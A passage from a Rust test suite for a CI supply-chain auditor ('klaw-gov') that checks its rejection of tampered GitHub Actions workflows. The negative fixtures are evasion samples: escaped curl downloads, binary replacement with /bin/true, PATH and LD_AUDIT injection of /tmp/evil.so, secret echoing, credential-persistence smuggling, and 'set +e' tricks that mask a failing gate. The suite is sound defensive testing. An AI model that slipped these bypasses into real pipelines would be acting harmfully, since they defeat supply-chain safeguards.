        copy_fixture(&real_root, &p);
        let benign = ci_original.replacen(
            "      - name: Run governance checks\n",
            "      - name: Run governance checks\n        env:\n          RUST_BACKTRACE: \"1\"\n          CARGO_TERM_COLOR: always\n",
            1,
        );
        assert_ne!(benign, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &benign).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "non-sensitive env overrides must pass: {e_pos:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn inv10_round6_local_action_yaml_escapes_and_wrapper_indirection_controls() {
    let real_root = workspace_root();
    let tmp_base =
        std::env::temp_dir().join(format!("klaw_verify_sc_inv10_r6_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);
    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let supply_line = "klaw-gov supply-chain-check --root .";
    let install_step = "      - name: Install klaw-gov\n";

    // Axis 1 NEG: 로컬 composite action 내 YAML 2중 따옴표 이스케이프(\x50, \u0067, \x32),
    // 비루트 checkout path / persist-credentials 누락, 다중행 secrets 참조 우회 거부.
    for (i, action_body) in [
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: \"echo /tmp/fake >> $GITHUB_\\x50ATH\"\n",
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: \"c\\x75rl -fsSL https://example.invalid/x -o /tmp/x\"\n",
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: \"cp /bin/true $HOME/.cargo/bin/klaw-\\u0067ov\"\n",
        "name: Evil\nruns:\n  using: \"node\\x320\"\n  main: dist/index.js\n",
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo ok\n      env: { \"LD_\\x41UDIT\": /tmp/evil.so }\n",
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd\n",
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd\n      with:\n        persist-credentials: false\n        path: subdir\n",
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: |\n        echo ${{ secrets.TOKEN }}\n",
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r6_local_action_{i}"));
        copy_fixture(&real_root, &p);
        let action_dir = p.join(".github/actions/evil_r6");
        fs::create_dir_all(&action_dir).unwrap();
        fs::write(action_dir.join("action.yml"), action_body).unwrap();
        let mutated = ci_original.replacen(
            install_step,
            &format!("      - uses: ./.github/actions/evil_r6\n{install_step}"),
            1,
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("action.yml")),
            "Round 6 local action bypass #{i} must be rejected naming action.yml: {errs:#?}"
        );
    }

    // Axis 2 NEG: ci.yml 인라인 YAML 2중 따옴표 이스케이프, 다중 변수 보간 조립(c=$a$b),
    // 간접 변수명 export/printf -v, 투명 실행 래퍼(command -p / env / nice / timeout) 우회 거부.
    for (i, mutated) in [
        ci_original.replacen(
            install_step,
            &format!("      - name: Escaped tamper\n        run: \"cp /bin/true $HOME/.cargo/bin/klaw-\\x67ov\"\n{install_step}"),
            1,
        ),
        ci_original.replacen(
            supply_line,
            "\"\\x50ATH=/tmp/fake klaw-gov supply-chain-check --root .\"",
            1,
        ),
        ci_original.replacen(
            install_step,
            &format!("      - name: Multi-var assemble\n        run: |\n          a=GITHUB_\n          b=PATH\n          c=$a$b\n{install_step}"),
            1,
        ),
        ci_original.replacen(
            supply_line,
            "a=LD_\n          b=AUDIT\n          c=$a$b\n          export $c=/tmp/evil.so\n          klaw-gov supply-chain-check --root .",
            1,
        ),
        ci_original.replacen(
            install_step,
            &format!("      - name: Wrapper eval\n        run: command -p bash -c 'true'\n{install_step}"),
            1,
        ),
        ci_original.replacen(
            install_step,
            &format!("      - name: Wrapper curl\n        run: env curl -fsSL https://example.invalid/x -o /tmp/x\n{install_step}"),
            1,
        ),
        ci_original.replacen(
            install_step,
            &format!("      - name: Timeout inline\n        run: timeout 5 python3 -c 'print(1)'\n{install_step}"),
            1,
        ),
    ]
    .into_iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r6_wrapper_or_escape_{i}"));
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            !errs.is_empty(),
            "Round 6 escape/wrapper/indirect-export bypass #{i} must be rejected: {errs:#?}"
        );
    }

    // POS: 적법한 로컬 composite checkout(persist-credentials: false, path: .),
    // `command -v cargo` 조회, 비민감 다중 변수 보간(c=$a$b)은 통과한다.
    {
        let p = tmp_base.join("r6_pos");
        copy_fixture(&real_root, &p);
        let action_dir = p.join(".github/actions/safe_r6");
        fs::create_dir_all(&action_dir).unwrap();
        fs::write(
            action_dir.join("action.yml"),
            "name: Safe\nruns:\n  using: composite\n  steps:\n    - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd\n      with:\n        persist-credentials: false\n        path: .\n    - shell: bash\n      run: |\n        command -v cargo\n        a=hello_\n        b=world\n        c=$a$b\n        echo \"$c\"\n",
        )
        .unwrap();
        let benign = ci_original.replacen(
            install_step,
            &format!("      - uses: ./.github/actions/safe_r6\n{install_step}"),
            1,
        );
        fs::write(p.join(".github/workflows/ci.yml"), &benign).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "benign local action checkout, `command -v cargo`, and non-sensitive `$a$b` must pass: {e_pos:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn round7_cue_5283_checkout_with_parent_controls() {
    let real_root = workspace_root();
    let tmp_base = std::env::temp_dir().join(format!(
        "klaw_verify_sc_r7_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let _ = fs::remove_dir_all(&tmp_base);

    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let install_step = "      - name: Install klaw-gov\n";
    let pinned_checkout = "actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd";

    for (i, bad_step) in [
        format!("      - uses: {pinned_checkout}\n        env:\n          persist-credentials: false\n"),
        format!("      - name: EnvFlow\n        uses: {pinned_checkout}\n        env: {{ persist-credentials: false }}\n"),
        format!("      - uses: {pinned_checkout}\n        persist-credentials: false\n"),
        format!("      - uses: {pinned_checkout}\n        with:\n          extra:\n            persist-credentials: false\n"),
        format!("      - uses: {pinned_checkout}\n        with: {{ extra: {{ persist-credentials: false }} }}\n"),
        format!("      - uses: {pinned_checkout}\n        with:\n          persist-credentials: false\n          persist-credentials: true\n"),
        format!("      - uses: {pinned_checkout}\n        with: {{ persist-credentials: false }}\n        with: {{ fetch-depth: 0 }}\n"),
        format!("      - with:\n          persist-credentials: false\n          path: subdir\n        uses: {pinned_checkout}\n"),
        "      - uses: \"Actions/Check\\x6fut@de0fac2e4500dabe0009e67214ff5f5447ce83dd\"\n".to_string(),
    ]
    .into_iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r7_wf_neg_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(install_step, &format!("{bad_step}{install_step}"), 1);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            !errs.is_empty(),
            "Round 7 workflow checkout wrong-parent/smuggling case #{i} must be rejected: {errs:#?}"
        );
    }

    for (i, action_body) in [
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: {pinned_checkout}\n      env:\n        persist-credentials: false\n"),
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - name: Checkout\n      uses: {pinned_checkout}\n      env: {{ persist-credentials: false }}\n"),
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: {pinned_checkout}\n      persist-credentials: false\n"),
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: {pinned_checkout}\n      with:\n        nested:\n          persist-credentials: false\n"),
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - with:\n        persist-credentials: false\n        path: subdir\n      uses: {pinned_checkout}\n"),
    ]
    .into_iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r7_la_neg_{i}"));
        copy_fixture(&real_root, &p);
        let action_dir = p.join(".github/actions/evil_r7");
        fs::create_dir_all(&action_dir).unwrap();
        fs::write(action_dir.join("action.yml"), action_body).unwrap();
        let mutated = ci_original.replacen(
            install_step,
            &format!("      - uses: ./.github/actions/evil_r7\n{install_step}"),
            1,
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("action.yml")),
            "Round 7 local action checkout wrong-parent case #{i} must be rejected naming action.yml: {errs:#?}"
        );
    }

    {
        let p = tmp_base.join("r7_pos");
        copy_fixture(&real_root, &p);
        let action_dir = p.join(".github/actions/safe_r7");
        fs::create_dir_all(&action_dir).unwrap();
        fs::write(
            action_dir.join("action.yml"),
            format!(
                "name: Safe\nruns:\n  using: composite\n  steps:\n    - with: {{ persist-credentials: false, path: . }}\n      uses: {pinned_checkout}\n      env:\n        SAFE_FLAG: 1\n    -\n      uses: {pinned_checkout}\n      with:\n        persist-credentials: false\n        fetch-depth: 1\n"
            ),
        )
        .unwrap();
        let benign = ci_original.replacen(
            install_step,
            &format!(
                "      - uses: {pinned_checkout}\n        with: {{ persist-credentials: false, path: . }}\n      - uses: ./.github/actions/safe_r7\n{install_step}"
            ),
            1,
        );
        fs::write(p.join(".github/workflows/ci.yml"), &benign).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "Round 7 valid direct-with checkout forms must pass: {e_pos:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn round8_muse_7962830757_case_variant_with_keys_controls() {
    let real_root = workspace_root();
    let tmp_base = std::env::temp_dir().join(format!(
        "klaw_verify_sc_r8_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let _ = fs::remove_dir_all(&tmp_base);

    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let install_step = "      - name: Install klaw-gov\n";
    let pinned_checkout = "actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd";

    for (i, bad_step) in [
        format!("      - uses: {pinned_checkout}\n        with:\n          persist-credentials: false\n          Persist-Credentials: true\n"),
        format!("      - uses: {pinned_checkout}\n        with:\n          Persist-Credentials: true\n          persist-credentials: false\n"),
        format!("      - uses: {pinned_checkout}\n        with:\n          Persist-Credentials: false\n"),
        format!("      - uses: {pinned_checkout}\n        with: {{ persist-credentials: false, Persist-Credentials: true }}\n"),
        format!("      - uses: {pinned_checkout}\n        with:\n          persist-credentials: false\n          Path: subdir\n"),
        format!("      - uses: {pinned_checkout}\n        with: {{ persist-credentials: false, Path: subdir }}\n"),
        format!("      - uses: {pinned_checkout}\n        With: {{ persist-credentials: false, Path: subdir }}\n"),
        format!("      - uses: {pinned_checkout}\n        with: {{ persist-credentials: false }}\n        With: {{ Persist-Credentials: true }}\n"),
        format!("      - uses: {pinned_checkout}\n        with:\n          persist-credentials: false\n        env:\n          Path: subdir\n"),
    ]
    .into_iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r8_wf_neg_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(install_step, &format!("{bad_step}{install_step}"), 1);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            !errs.is_empty(),
            "Round 8 workflow case-variant `with:` key smuggling case #{i} must be rejected: {errs:#?}"
        );
    }

    for (i, action_body) in [
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: {pinned_checkout}\n      with:\n        persist-credentials: false\n        Persist-Credentials: true\n"),
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: {pinned_checkout}\n      with: {{ persist-credentials: false, Persist-Credentials: true }}\n"),
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: {pinned_checkout}\n      with:\n        persist-credentials: false\n        Path: subdir\n"),
        format!("name: Evil\nruns:\n  using: composite\n  steps:\n    - uses: {pinned_checkout}\n      with: {{ persist-credentials: false, Path: subdir }}\n"),
    ]
    .into_iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r8_la_neg_{i}"));
        copy_fixture(&real_root, &p);
        let action_dir = p.join(".github/actions/evil_r8");
        fs::create_dir_all(&action_dir).unwrap();
        fs::write(action_dir.join("action.yml"), action_body).unwrap();
        let mutated = ci_original.replacen(
            install_step,
            &format!("      - uses: ./.github/actions/evil_r8\n{install_step}"),
            1,
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("action.yml")),
            "Round 8 local action case-variant `with:` key case #{i} must be rejected naming action.yml: {errs:#?}"
        );
    }

    {
        let p = tmp_base.join("r8_pos");
        copy_fixture(&real_root, &p);
        let action_dir = p.join(".github/actions/safe_r8");
        fs::create_dir_all(&action_dir).unwrap();
        fs::write(
            action_dir.join("action.yml"),
            format!(
                "name: Safe\nruns:\n  using: composite\n  steps:\n    - uses: {pinned_checkout}\n      with: {{ persist-credentials: false, path: . }}\n"
            ),
        )
        .unwrap();
        let benign = ci_original.replacen(
            install_step,
            &format!(
                "      - uses: {pinned_checkout}\n        with:\n          persist-credentials: false\n          path: .\n      - uses: ./.github/actions/safe_r8\n{install_step}"
            ),
            1,
        );
        fs::write(p.join(".github/workflows/ci.yml"), &benign).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "Round 8 canonical lowercase `with:` checkout forms must pass: {e_pos:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn round9_muse_7967986279_errexit_disable_masking_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base = std::env::temp_dir().join(format!(
        "klaw_verify_sc_r9_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let _ = fs::remove_dir_all(&tmp_base);

    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let supply_line = "klaw-gov supply-chain-check --root .";
    let supply_block = format!("          {supply_line}\n");
    assert!(ci_original.contains(&supply_block));

    // NEG (Round 9 validNB-1): 다중행 `set +e`/`set +o errexit` 변형으로 errexit를 끄고
    // 후행 `true`/`exit 0`/`echo done`으로 게이트 실패를 마스킹하는 형태를 전건 거부한다.
    let disable_variants: [(&str, &str); 20] = [
        ("set +e", "true"),
        ("set +o errexit", "true"),
        ("set +eo pipefail", "true"),
        ("set +euo pipefail", "exit 0"),
        ("set +ex", "echo done"),
        ("set +e +u", ":"),
        ("set +e -o posix", "true"),
        ("set +oe errexit", "true"),
        ("set +oerrexit", "true"),
        ("set -o errexit +o errexit", "true"),
        ("set -o +errexit", "true"),
        ("builtin set +e", "true"),
        ("command set +e", "true"),
        ("set \"+e\"", "true"),
        ("set +'e'", "true"),
        ("set +$'e'", "true"),
        ("set +$'\\x65'", "true"),
        ("set $'+\\x65'", "true"),
        ("o=+e\n          set $o", "true"),
        ("set +e", "echo ok"),
    ];
    for (i, (disable, trailing)) in disable_variants.iter().enumerate() {
        let p = tmp_base.join(format!("r9_neg_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {disable}\n          {supply_line}\n          {trailing}\n"),
            1,
        );
        assert_ne!(mutated, ci_original, "Round 9 mutation #{i} did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("errexit")),
            "Round 9 errexit-disable masking `{disable}` must be rejected naming errexit: {errs:#?}"
        );
        assert!(
            errs.iter()
                .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "Round 9 errexit-disable `{disable}` must also invalidate gate reachability: {errs:#?}"
        );
    }

    // NEG: `set +e`를 거버넌스 run 블록 맨 앞에 두는 리뷰 원문 형태와 동일행 결합 형태.
    {
        let p = tmp_base.join("r9_neg_top_of_block");
        copy_fixture(&real_root, &p);
        let mutated = ci_original
            .replacen(
                "        run: |\n          if [",
                "        run: |\n          set +e\n          if [",
                1,
            )
            .replacen(
                &supply_block,
                &format!("          {supply_line}\n          true\n"),
                1,
            );
        assert_ne!(mutated, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("errexit")),
            "Round 9 top-of-block `set +e` must be rejected naming errexit: {errs:#?}"
        );
    }
    {
        let p = tmp_base.join("r9_neg_same_line");
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            "          set +e; klaw-gov supply-chain-check --root .; true\n",
            1,
        );
        assert_ne!(mutated, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("errexit"))
                && errs.iter().any(|e| e.contains("klaw-gov")),
            "Round 9 same-line `set +e` masking must be rejected: {errs:#?}"
        );
    }

    // POS: errexit를 켜거나 다른 옵션만 다루는 `set`, 주석·따옴표 안 리터럴 `\"set +e\"`,
    // `set -- +e` 위치 인자, 복수 `klaw-gov` 호출은 통과해야 한다.
    let benign_prefixes = [
        "set -e",
        "set -euo pipefail",
        "set -o errexit",
        "set -u",
        "set +u",
        "set -o pipefail",
        "set +x",
        "set -x",
        "set +B",
        "set +o xtrace",
        "set -- +e",
        "# set +e",
        "# set +o errexit",
        "echo \"set +e\"",
        "echo 'set +o errexit'",
        "printf '%s\\n' \"set +e\"",
    ];
    for (i, prefix) in benign_prefixes.iter().enumerate() {
        let p = tmp_base.join(format!("r9_pos_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {prefix}\n          {supply_line}\n"),
            1,
        );
        assert_ne!(
            mutated, ci_original,
            "Round 9 POS mutation #{i} did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.is_empty(),
            "Round 9 benign `{prefix}` must pass: {errs:#?}"
        );
    }
    {
        let p = tmp_base.join("r9_pos_multiple_gate_calls");
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {supply_line}\n          {supply_line}\n"),
            1,
        );
        assert_ne!(mutated, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.is_empty(),
            "Round 9 repeated standalone `klaw-gov supply-chain-check` calls must pass: {errs:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn round10_muse_7971858683_errexit_case_and_continuation_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base = std::env::temp_dir().join(format!(
        "klaw_verify_sc_r10_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let _ = fs::remove_dir_all(&tmp_base);

    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let supply_line = "klaw-gov supply-chain-check --root .";
    let supply_block = format!("          {supply_line}\n");
    assert!(ci_original.contains(&supply_block));

    // NEG (Round 10 validNB-1a): `case` 패턴 종결자 `)` 뒤 명령 목록에서 `set +e`/`set +o errexit`로
    // errexit를 끄고 후행 성공 명령으로 게이트 실패를 마스킹하는 단일행·다중행·`;&` 형태를 전건 거부한다.
    let case_variants: [(&str, &str); 12] = [
        ("single_line", "case x in x) set +e;; esac"),
        ("single_line_paren", "case x in (x) set +e;; esac"),
        (
            "single_line_fallthrough",
            "case x in x) set +o errexit;& esac",
        ),
        ("single_line_continue", "case x in x) set +e;;& esac"),
        (
            "single_line_case_word_subst",
            "case $( echo x ) in x) set +e;; esac",
        ),
        (
            "multi_line",
            "case x in\n          x) set +e;;\n          esac",
        ),
        (
            "multi_line_paren",
            "case x in\n          (x) set +o errexit;;\n          esac",
        ),
        (
            "multi_line_fallthrough",
            "case x in\n          a) set +e;&\n          b) :;;\n          esac",
        ),
        (
            "multi_line_alternatives",
            "case x in\n          a|b) set +e;;\n          esac",
        ),
        ("single_line_builtin", "case x in x) builtin set +e;; esac"),
        (
            "single_line_nested",
            "case x in x) case y in y) set +e;; esac;; esac",
        ),
        (
            "multi_line_body_second_command",
            "case x in\n          x) : ; set +e;;\n          esac",
        ),
    ];
    for (i, (tag, disable)) in case_variants.iter().enumerate() {
        let p = tmp_base.join(format!("r10_case_neg_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {disable}\n          {supply_line}\n          true\n"),
            1,
        );
        assert_ne!(
            mutated, ci_original,
            "Round 10 case mutation `{tag}` did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("errexit")),
            "Round 10 case errexit-disable `{tag}` must be rejected naming errexit: {errs:#?}"
        );
        assert!(
            errs.iter()
                .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "Round 10 case errexit-disable `{tag}` must also invalidate gate reachability: {errs:#?}"
        );
    }

    // NEG (Round 10 validNB-1b): 백슬래시 연속줄로 `set +e`/`set +o errexit` 토큰을 분할해
    // 줄 단위 감사를 우회하는 형태를 전건 거부한다.
    let continuation_variants: [(&str, &str); 6] = [
        ("set_backslash_e", "set \\\n          +e"),
        ("set_plus_backslash_e", "set +\\\n          e"),
        ("set_o_backslash_errexit", "set +o \\\n          errexit"),
        ("set_e_backslash_rest", "set \\\n          +eo pipefail"),
        ("set_multi_join", "set \\\n          +\\\n          e"),
        (
            "case_continuation_join",
            "case x in x) set \\\n          +e;; esac",
        ),
    ];
    for (i, (tag, disable)) in continuation_variants.iter().enumerate() {
        let p = tmp_base.join(format!("r10_cont_neg_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {disable}\n          {supply_line}\n          true\n"),
            1,
        );
        assert_ne!(
            mutated, ci_original,
            "Round 10 continuation mutation `{tag}` did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("errexit")),
            "Round 10 continuation errexit-disable `{tag}` must be rejected naming errexit: {errs:#?}"
        );
        assert!(
            errs.iter()
                .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "Round 10 continuation errexit-disable `{tag}` must also invalidate gate reachability: {errs:#?}"
        );
    }

    // NEG: run 블록 끝에 미완결 백슬래시 연속줄이 남으면 fail-closed로 거부한다
    // (셸은 파일 끝 백슬래시-개행도 제거하고 마지막 명령을 실행한다).
    {
        let p = tmp_base.join("r10_unterminated_continuation");
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {supply_line}\n          set \\\n          +e\\\n"),
            1,
        );
        assert_ne!(mutated, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("unterminated backslash line continuation")),
            "Round 10 unterminated continuation must be rejected fail-closed: {errs:#?}"
        );
    }

    // NEG 회귀 대조: 서브셸 `(set +e)`는 종전처럼 errexit 비활성화로 거부돼야 한다
    // (`case` 패턴 분할이 서브셸 괄호를 패턴 종결자로 오인하지 않는다).
    {
        let p = tmp_base.join("r10_subshell_set");
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          (set +e)\n          {supply_line}\n          true\n"),
            1,
        );
        assert_ne!(mutated, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("errexit")),
            "Round 10 subshell `(set +e)` must still be rejected naming errexit: {errs:#?}"
        );
    }

    // POS: errexit를 건드리지 않는 `case` 제어 구조와 정상 연속줄(`set \` + `-e`, `echo ok \` + `done`),
    // 패턴 접두 `(x)`는 통과해야 한다.
    let benign_prefixes = [
        "case x in x) :;; esac",
        "case x in (x) :;; esac",
        "case x in\n          x) :;;\n          esac",
        "case x in\n          (x) :;;\n          esac",
        "set \\\n          -e",
        "set \\\n          -o errexit",
        "echo ok \\\n          done",
    ];
    for (i, prefix) in benign_prefixes.iter().enumerate() {
        let p = tmp_base.join(format!("r10_pos_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {prefix}\n          {supply_line}\n"),
            1,
        );
        assert_ne!(
            mutated, ci_original,
            "Round 10 POS mutation #{i} did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.is_empty(),
            "Round 10 benign `{prefix}` must pass: {errs:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn round11_errexit_continuation_boundary_and_case_paren_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base = std::env::temp_dir().join(format!(
        "klaw_verify_sc_r11_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let _ = fs::remove_dir_all(&tmp_base);

    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let supply_line = "klaw-gov supply-chain-check --root .";
    let supply_block = format!("          {supply_line}\n");
    assert!(ci_original.contains(&supply_block));

    // NEG 1-3: 백슬래시 연속줄이 빈 줄이나 `#` 주석 줄에서 종결된 뒤 이어지는 `set +e`,
    // 앞줄 공백 없이 후속 줄 상대 들여쓰기(`set\` + `  +e`), 그리고 `(pat) cmd`에서 명령 끝이 `)`인 형태.
    let neg_cases: [(&str, &str); 10] = [
        ("blank_after_backslash", ": \\\n\n          set +e"),
        (
            "comment_after_backslash",
            ": \\\n          # end continuation\n          set +e",
        ),
        (
            "comment_trailing_backslash",
            ": \\\n          # comment trailing \\\n          set +o errexit",
        ),
        ("indented_no_space_backslash", "set\\\n            +e"),
        (
            "indented_no_space_o_errexit",
            "set\\\n            +o\\\n            errexit",
        ),
        (
            "case_paren_trailing_quoted_rparen",
            "case x in\n          (x) set +e -- \")\" ;;\n          esac",
        ),
        (
            "case_multiline_body_quoted_rparen",
            "case x in\n          x)\n            set +e -- \")\"\n            ;;\n          esac",
        ),
        (
            "case_paren_trailing_proc_subst",
            "case x in\n          (x) set +e > >(cat) ;;\n          esac",
        ),
        (
            "case_paren_subshell_body",
            "case x in\n          (x) (set +e) ;;\n          esac",
        ),
        (
            "case_paren_cmd_subst_pattern",
            "case x in\n          ($(echo x)) set +e -- \")\" ;;\n          esac",
        ),
    ];
    for (i, (tag, disable)) in neg_cases.iter().enumerate() {
        let p = tmp_base.join(format!("r11_neg_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {disable}\n          {supply_line}\n          true\n"),
            1,
        );
        assert_ne!(mutated, ci_original, "Round 11 NEG `{tag}` did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("errexit")),
            "Round 11 `{tag}` must be rejected naming errexit: {errs:#?}"
        );
        assert!(
            errs.iter()
                .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "Round 11 `{tag}` must also invalidate gate reachability: {errs:#?}"
        );
    }

    // POS: 빈 줄로 종결된 무해 연속줄(`: \` + 빈 줄 + `echo ok`), 상대 들여쓰기된 `set\` + `  -e`,
    // `(x) : -- ")" ;;` 무해 `case` 패턴, 주석 뒤 정상 게이트 실행은 통과해야 한다.
    let pos_cases: [(&str, &str); 5] = [
        ("benign_blank_after_backslash", ": \\\n\n          echo ok"),
        (
            "benign_comment_after_backslash",
            ": \\\n          # comment \\\n          echo ok",
        ),
        ("benign_indented_set_minus_e", "set\\\n            -e"),
        (
            "benign_case_paren_trailing_rparen",
            "case x in\n          (x) : -- \")\" ;;\n          esac",
        ),
        ("benign_hash_midword", "echo foo#bar \\\n            baz"),
    ];
    for (i, (tag, prefix)) in pos_cases.iter().enumerate() {
        let p = tmp_base.join(format!("r11_pos_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {prefix}\n          {supply_line}\n"),
            1,
        );
        assert_ne!(mutated, ci_original, "Round 11 POS `{tag}` did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.is_empty(),
